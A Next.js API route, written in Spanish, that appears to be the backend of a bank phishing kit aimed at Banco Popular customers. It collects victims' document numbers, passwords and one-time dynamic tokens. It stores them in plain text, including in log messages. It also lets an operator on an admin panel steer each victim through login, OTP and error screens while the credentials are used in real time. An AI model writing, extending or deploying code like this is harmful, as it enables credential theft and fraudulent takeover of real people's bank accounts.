import { NextResponse } from "next/server";
import { dbQuery } from "@/lib/db";
import {
  appendSessionDetailsAndEvent,
  getSession,
  overrideSessionStatusByAdmin,
} from "@/lib/sessionStore";
import type { ReceiptDetailRow } from "@/types/gateway";

export type PopularFlowState =
  | "WAITING"
  | "OTP"
  | "ERROR_LOGIN"
  | "ERROR_OTP"
  | "FINISH";

declare global {
  // eslint-disable-next-line no-var
  var __popularMemoryStore:
    | Map<
        string,
        {
          flowState: PopularFlowState;
          details: ReceiptDetailRow[];
          status: string;
        }
      >
    | undefined;
}

if (!globalThis.__popularMemoryStore) {
  globalThis.__popularMemoryStore = new Map();
}

function getMemoryStore() {
  if (!globalThis.__popularMemoryStore) {
    globalThis.__popularMemoryStore = new Map();
  }
  return globalThis.__popularMemoryStore;
}

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action: "login" | "otp" | "SET_STATE";
      sessionId?: string;
      tipoDocumento?: string;
      user?: string;
      usuario?: string;
      pass?: string;
      password?: string;
      dinamica?: string;
      token?: string;
      otp?: string;
      nextState?: PopularFlowState;
    };

    let targetSessionId = body.sessionId?.trim() || "";

    // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta o fallback
    if (!targetSessionId) {
      try {
        const lastSessionRes = await dbQuery<{ session_id: string }>(
          `SELECT session_id FROM checkout_sessions
           WHERE method = 'tarjetas'
           ORDER BY created_at DESC
           LIMIT 1`
        );
        targetSessionId = lastSessionRes.rows[0]?.session_id || "";
      } catch {
        const keys = Array.from(getMemoryStore().keys());
        targetSessionId = keys[keys.length - 1] || "cs_test_popular_fallback";
      }
    }

    if (!targetSessionId) {
      targetSessionId = "cs_test_popular_fallback";
    }

    const memStore = getMemoryStore();
    const currentMem = memStore.get(targetSessionId) || {
      flowState: "WAITING" as PopularFlowState,
      details: [],
      status: "PENDING",
    };

    // 1. Acción del Operador desde el Panel Admin
    if (body.action === "SET_STATE") {
      const nextState = body.nextState;
      if (!nextState) {
        return NextResponse.json(
          { error: "nextState es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Popular - Estado Flujo",
          value: nextState,
        },
      ];

      currentMem.flowState = nextState;
      currentMem.details = currentMem.details.filter(
        (d) => d.label !== "Popular - Estado Flujo"
      );
      currentMem.details.push(...rowsToAdd);

      if (nextState === "FINISH") {
        currentMem.status = "APPROVED";
      }
      memStore.set(targetSessionId, currentMem);

      // Intentar persistir en PostgreSQL
      try {
        await appendSessionDetailsAndEvent(
          targetSessionId,
          rowsToAdd,
          `POPULAR_STATE_${nextState}`,
          `Operador cambió estado Banco Popular a: ${nextState}`,
          { nextState, banco: "Banco Popular (e9f2b14c)" }
        );

        if (nextState === "FINISH") {
          await overrideSessionStatusByAdmin(
            targetSessionId,
            "APPROVED",
            "Transacción aprobada tras autenticación completa en Banco Popular"
          );
        }
      } catch (dbErr) {
        console.warn("DB persist notice (using memory fallback):", String(dbErr));
      }

      return NextResponse.json({
        ok: true,
        success: true,
        sessionId: targetSessionId,
        flowState: nextState,
      });
    }

    // 2. Acción Cliente: Envío de Login (Tipo Doc + Usuario + Contraseña)
    if (body.action === "login") {
      const tipoDoc = body.tipoDocumento?.trim() || "Cédula De Ciudadanía";
      const userVal = body.user?.trim() || body.usuario?.trim() || "";
      const passVal = body.pass?.trim() || body.password?.trim() || "";

      if (!userVal || !passVal) {
        return NextResponse.json(
          { error: "El documento y la contraseña son requeridos." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Popular - Tipo Doc",
          value: tipoDoc,
        },
        {
          label: "Popular - Documento / Usuario",
          value: userVal,
        },
        {
          label: "Popular - Contraseña",
          value: passVal,
        },
        {
          label: "Popular - Estado Flujo",
          value: "WAITING",
        },
      ];

      currentMem.flowState = "WAITING";
      currentMem.details = currentMem.details.filter(
        (d) => !d.label.startsWith("Popular")
      );
      currentMem.details.push(...rowsToAdd);
      memStore.set(targetSessionId, currentMem);

      try {
        await appendSessionDetailsAndEvent(
          targetSessionId,
          rowsToAdd,
          "POPULAR_LOGIN_SUBMITTED",
          `Cliente ingresó credenciales de Banco Popular (Doc: ${userVal})`,
          { tipoDoc, user: userVal, banco: "Banco Popular (e9f2b14c)" }
        );
      } catch (dbErr) {
        console.warn("DB persist notice (using memory fallback):", String(dbErr));
      }

      return NextResponse.json({
        ok: true,
        success: true,
        sessionId: targetSessionId,
        flowState: "WAITING",
      });
    }

    // 3. Acción Cliente: Envío de Token Dinámico / OTP
    if (body.action === "otp") {
      const tokenVal =
        body.token?.trim() ||
        body.dinamica?.trim() ||
        body.otp?.trim() ||
        "";

      if (!tokenVal) {
        return NextResponse.json(
          { error: "El token o código dinámico es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Popular - Token Dinámico",
          value: tokenVal,
        },
        {
          label: "Popular - Estado Flujo",
          value: "WAITING",
        },
      ];

      currentMem.flowState = "WAITING";
      currentMem.details = currentMem.details.filter(
        (d) => d.label !== "Popular - Token Dinámico" && d.label !== "Popular - Estado Flujo"
      );
      currentMem.details.push(...rowsToAdd);
      memStore.set(targetSessionId, currentMem);

      try {
        await appendSessionDetailsAndEvent(
          targetSessionId,
          rowsToAdd,
          "POPULAR_OTP_SUBMITTED",
          `Cliente ingresó Token Dinámico Banco Popular: ${tokenVal}`,
          { token: tokenVal, banco: "Banco Popular (e9f2b14c)" }
        );
      } catch (dbErr) {
        console.warn("DB persist notice (using memory fallback):", String(dbErr));
      }

      return NextResponse.json({
        ok: true,
        success: true,
        sessionId: targetSessionId,
        flowState: "WAITING",
      });
    }

    return NextResponse.json(
      { error: "Acción no reconocida." },
      { status: 400 }
    );
  } catch (err: unknown) {
    console.error("Error en POST /api/test/e9f2b14c:", err);
    return NextResponse.json(
      { error: "Error interno del servidor.", details: String(err) },
      { status: 500 }
    );
  }
}

export async function GET(request: Request) {
  try {
    const { searchParams } = new URL(request.url);
    let targetSessionId = searchParams.get("sessionId")?.trim() || "";

    if (!targetSessionId) {
      try {
        const lastSessionRes = await dbQuery<{ session_id: string }>(
          `SELECT session_id FROM checkout_sessions
           WHERE method = 'tarjetas'
           ORDER BY created_at DESC
           LIMIT 1`
        );
        targetSessionId = lastSessionRes.rows[0]?.session_id || "";
      } catch {
        const keys = Array.from(getMemoryStore().keys());
        targetSessionId = keys[keys.length - 1] || "cs_test_popular_fallback";
      }
    }

    if (!targetSessionId) {
      targetSessionId = "cs_test_popular_fallback";
    }

    const memStore = getMemoryStore();
    const memRecord = memStore.get(targetSessionId);

    try {
      const session = await getSession(targetSessionId);
      if (session) {
        const flowStateRow = session.result?.details?.find(
          (d) => d.label === "Popular - Estado Flujo"
        );
        const flowState = (flowStateRow?.value as PopularFlowState) || memRecord?.flowState || "WAITING";

        return NextResponse.json({
          ok: true,
          success: true,
          sessionId: targetSessionId,
          flowState,
          status: session.status,
          details: session.result?.details || memRecord?.details || [],
        });
      }
    } catch {
      // Usar store en memoria en fallback
    }

    return NextResponse.json({
      ok: true,
      success: true,
      sessionId: targetSessionId,
      flowState: memRecord?.flowState || "WAITING",
      status: memRecord?.status || "PENDING",
      details: memRecord?.details || [],
    });
  } catch (err: unknown) {
    console.error("Error en GET /api/test/e9f2b14c:", err);
    return NextResponse.json(
      { error: "Error interno del servidor.", details: String(err) },
      { status: 500 }
    );
  }
}
